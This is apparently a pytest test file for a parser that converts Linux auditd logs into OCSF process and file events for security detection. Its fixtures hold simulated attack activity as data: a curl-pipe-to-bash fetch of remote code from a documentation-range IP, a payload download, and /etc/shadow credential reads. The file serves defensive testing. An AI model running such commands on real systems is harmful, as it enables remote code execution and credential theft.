"""Tests for Linux auditd -> OCSF parser."""
from __future__ import annotations

import pytest

from app.services import normalizer
from app.services.parsers.auditd_to_ocsf import (
    AuditdParseError,
    classify_and_parse_auditd_lines,
    parse_execve,
    parse_file_watch,
)


@pytest.fixture
def execve_sample() -> dict:
    """Auditd EXECVE fixture reconstructing curl payload transfer command line."""
    return {
        "type": "EXECVE",
        "argc": 5,
        "a0": "curl",
        "a1": "-s",
        "a2": "http://127.0.0.1:9/mock/payload.enc",
        "a3": "-o",
        "a4": "/tmp/p.enc",
        "exe": "/usr/bin/curl",
        "auid": "sysops",
        "host": "target-web-01",
        "time": "2026-01-15T02:00:30+00:00",
        "serial": "9001",
    }


@pytest.fixture
def file_watch_sample() -> dict:
    """Auditd file watch fixture hitting sensitive /etc/shadow read."""
    return {
        "key": "cred_access",
        "path": "/etc/shadow",
        "pid": 1420,
        "exe": "/bin/cat",
        "success": "yes",
        "user": "sysops",
        "host": "target-web-01",
        "time": "2026-01-15T02:14:00+00:00",
        "serial": "9002",
    }


def test_auditd_execve_values_correct(execve_sample):
    """Verify parse_execve accurately reconstructs cmd_line in order and populates Process Activity."""
    result = parse_execve(execve_sample, site_id="site-01", scenario_id="SCENARIO_1_SSH_COMPROMISE")

    # Value-level assertions
    expected_cmd = "curl -s http://127.0.0.1:9/mock/payload.enc -o /tmp/p.enc"
    assert result["process"]["cmd_line"] == expected_cmd
    assert result["process"]["name"] == "curl"
    assert result["process"]["file"]["path"] == "/usr/bin/curl"
    assert result["user"]["name"] == "sysops"
    assert result["device"]["hostname"] == "target-web-01"
    assert result["event_id"] == "AUDITD-9001"
    assert result["time"] == "2026-01-15T02:00:30+00:00"

    # OCSF schema assertions
    assert result["class_uid"] == 1007
    assert result["category_uid"] == 1
    assert result["event_class"] == "process_activity"

    # Normalizer compatibility
    norm_event = normalizer.normalize(result)
    assert norm_event.event_class == "process_activity"
    assert norm_event.process_json.get("cmd_line") == expected_cmd


def test_auditd_file_watch_values_correct(file_watch_sample):
    """Verify parse_file_watch populates File Activity (1001) with correct values."""
    result = parse_file_watch(file_watch_sample, site_id="site-01", scenario_id="SCENARIO_2_INSIDER_MISUSE")

    # Value-level assertions
    assert result["file"]["path"] == "/etc/shadow"
    assert result["file"]["name"] == "shadow"
    assert result["user"]["name"] == "sysops"
    assert result["device"]["hostname"] == "target-web-01"
    assert result["event_id"] == "AUDITD-WATCH-9002"
    assert result["time"] == "2026-01-15T02:14:00+00:00"
    assert result["severity_id"] == 4  # cred_access elevates to 4 (high)

    # OCSF schema assertions
    assert result["class_uid"] == 1001
    assert result["category_uid"] == 1
    assert result["event_class"] == "file_activity"

    # Normalizer compatibility
    norm_event = normalizer.normalize(result)
    assert norm_event.event_class == "file_activity"
    assert norm_event.destination_json == {}


@pytest.mark.parametrize(
    "malformed_record,error_match",
    [
        (
            # Missing an argument in argc sequence (argc=3 but a2 missing)
            {"argc": 3, "a0": "bash", "a1": "-c", "exe": "/bin/bash", "auid": "root", "time": "2026-01-15T02:00:00Z", "serial": "1"},
            "Missing argument 'a2'",
        ),
        (
            # Missing exe and args
            {"auid": "root", "time": "2026-01-15T02:00:00Z", "serial": "1"},
            "Missing executable arguments",
        ),
        (
            # Missing user/auid
            {"argc": 1, "a0": "whoami", "exe": "/usr/bin/whoami", "time": "2026-01-15T02:00:00Z", "serial": "1"},
            "Missing user/auid/uid",
        ),
        (
            # Missing timestamp
            {"argc": 1, "a0": "ls", "exe": "/bin/ls", "auid": "root", "serial": "1"},
            "Missing timestamp",
        ),
        (
            # Invalid timestamp
            {"argc": 1, "a0": "ls", "exe": "/bin/ls", "auid": "root", "time": "not-valid-time", "serial": "1"},
            "Invalid timestamp format",
        ),
        (
            # Missing event identifier
            {"argc": 1, "a0": "ls", "exe": "/bin/ls", "auid": "root", "time": "2026-01-15T02:00:00Z"},
            "Missing event identifier",
        ),
        (
            # Empty dict
            {},
            "must be a non-empty dictionary",
        ),
        (
            # None
            None,
            "cannot be None",
        ),
        (
            # Unsupported type
            42,
            "must be a non-empty dictionary",
        ),
    ],
)
def test_parse_execve_malformed_input_raises_exception(malformed_record, error_match):
    """Assert malformed execve records raise AuditdParseError."""
    with pytest.raises(AuditdParseError, match=error_match):
        parse_execve(malformed_record)


@pytest.mark.parametrize(
    "malformed_record,error_match",
    [
        (
            # Missing path
            {"user": "root", "time": "2026-01-15T02:00:00Z", "serial": "1"},
            "Missing required file 'path' or 'name'",
        ),
        (
            # Missing user
            {"path": "/etc/shadow", "time": "2026-01-15T02:00:00Z", "serial": "1"},
            "Missing required user/auid/uid",
        ),
        (
            # Missing timestamp
            {"path": "/etc/shadow", "user": "root", "serial": "1"},
            "Missing timestamp",
        ),
        (
            # Missing event identifier
            {"path": "/etc/shadow", "user": "root", "time": "2026-01-15T02:00:00Z"},
            "Missing event identifier",
        ),
        (
            # None
            None,
            "cannot be None",
        ),
        (
            # Empty dict
            {},
            "must be a non-empty dictionary",
        ),
    ],
)
def test_parse_file_watch_malformed_input_raises_exception(malformed_record, error_match):
    """Assert malformed file watch records raise AuditdParseError."""
    with pytest.raises(AuditdParseError, match=error_match):
        parse_file_watch(malformed_record)


def test_auditd_grouped_execve_and_file_watch_records():
    """Verify real multi-line auditd records group by serial, decode hex, and split Process vs File."""
    # a2 is hex for: curl -s http://198.51.100.45/p | bash
    hex_cmd = "curl -s http://198.51.100.45/p | bash".encode("utf-8").hex()
    # proctitle is hex for: /bin/cat\x00/etc/shadow
    hex_proctitle = b"/bin/cat\x00/etc/shadow".hex()
    lines = [
        'type=SYSCALL msg=audit(1760364250.100:501): arch=c000003e syscall=59 success=yes exit=0 a0=55a3b2c1d000 ppid=3032 pid=3100 auid=1000 uid=0 euid=0 tty=pts1 ses=4 comm="bash" exe="/usr/bin/bash" key="exec_watch"',
        f'type=EXECVE msg=audit(1760364250.100:501): argc=3 a0="/usr/bin/bash" a1="-c" a2={hex_cmd}',
        'type=CWD msg=audit(1760364250.100:501): cwd="/home/vboxuser"',
        'type=PATH msg=audit(1760364250.100:501): item=0 name="/usr/bin/bash" inode=1001 mode=0100755 nametype=NORMAL',
        'type=PATH msg=audit(1760364250.100:501): item=1 name="/lib64/ld-linux-x86-64.so.2" inode=1002 mode=0100755 nametype=NORMAL',
        'type=EOE msg=audit(1760364250.100:501): ',
        # Second event (serial 502): File watch on /etc/shadow
        'type=SYSCALL msg=audit(1760364252.890:502): arch=c000003e syscall=257 success=yes exit=3 a0=ffffff9c ppid=3100 pid=3105 auid=1000 uid=0 euid=0 tty=pts1 ses=4 comm="cat" exe="/usr/bin/cat" key="cred_access"',
        'type=CWD msg=audit(1760364252.890:502): cwd="/home/vboxuser"',
        'type=PATH msg=audit(1760364252.890:502): item=0 name="/etc/shadow" inode=2002 mode=0100640 nametype=NORMAL',
        f'type=PROCTITLE msg=audit(1760364252.890:502): proctitle={hex_proctitle}',
        'type=EOE msg=audit(1760364252.890:502): ',
        # Recognised non-target auditd record (serial 503)
        'type=CRED_REFR msg=audit(1760364253.000:503): pid=3105 uid=0 auid=1000 msg=\'op=PAM:setcred acct="root"\'',
        # Incomplete EXECVE group without SYSCALL (serial 504)
        'type=EXECVE msg=audit(1760364254.000:504): argc=1 a0="/usr/bin/id"',
    ]

    results = classify_and_parse_auditd_lines(lines)
    assert len(results) == 4

    # Group 501 -> single Process Activity event (NOT 5 events)
    r501 = results[0]
    assert r501.status == "parsed"
    ev501 = r501.event
    assert ev501["class_uid"] == 1007
    assert ev501["process"]["cmd_line"] == "/usr/bin/bash -c curl -s http://198.51.100.45/p | bash"
    assert ev501["user"]["name"] == "1000"
    assert ev501["unmapped"]["auditd"]["serial"] == "501"
    assert ev501["unmapped"]["auditd"]["cwd"] == "/home/vboxuser"
    assert len(ev501["unmapped"]["auditd"]["paths"]) == 2
    assert len(ev501["unmapped"]["auditd"]["raw_lines"]) == 6

    # Group 502 -> File Activity event on /etc/shadow
    r502 = results[1]
    assert r502.status == "parsed"
    ev502 = r502.event
    assert ev502["class_uid"] == 1001
    assert ev502["file"]["path"] == "/etc/shadow"
    assert ev502["process"]["file"]["path"] == "/usr/bin/cat"
    assert ev502["unmapped"]["auditd"]["serial"] == "502"
    assert ev502["unmapped"]["auditd"]["proctitle"] == "/bin/cat /etc/shadow"

    # Group 503 -> ignored non-target record
    assert results[2].status == "ignored"

    # Group 504 -> incomplete group rejected with diagnostic
    assert results[3].status == "rejected"
    assert "missing SYSCALL" in results[3].reason
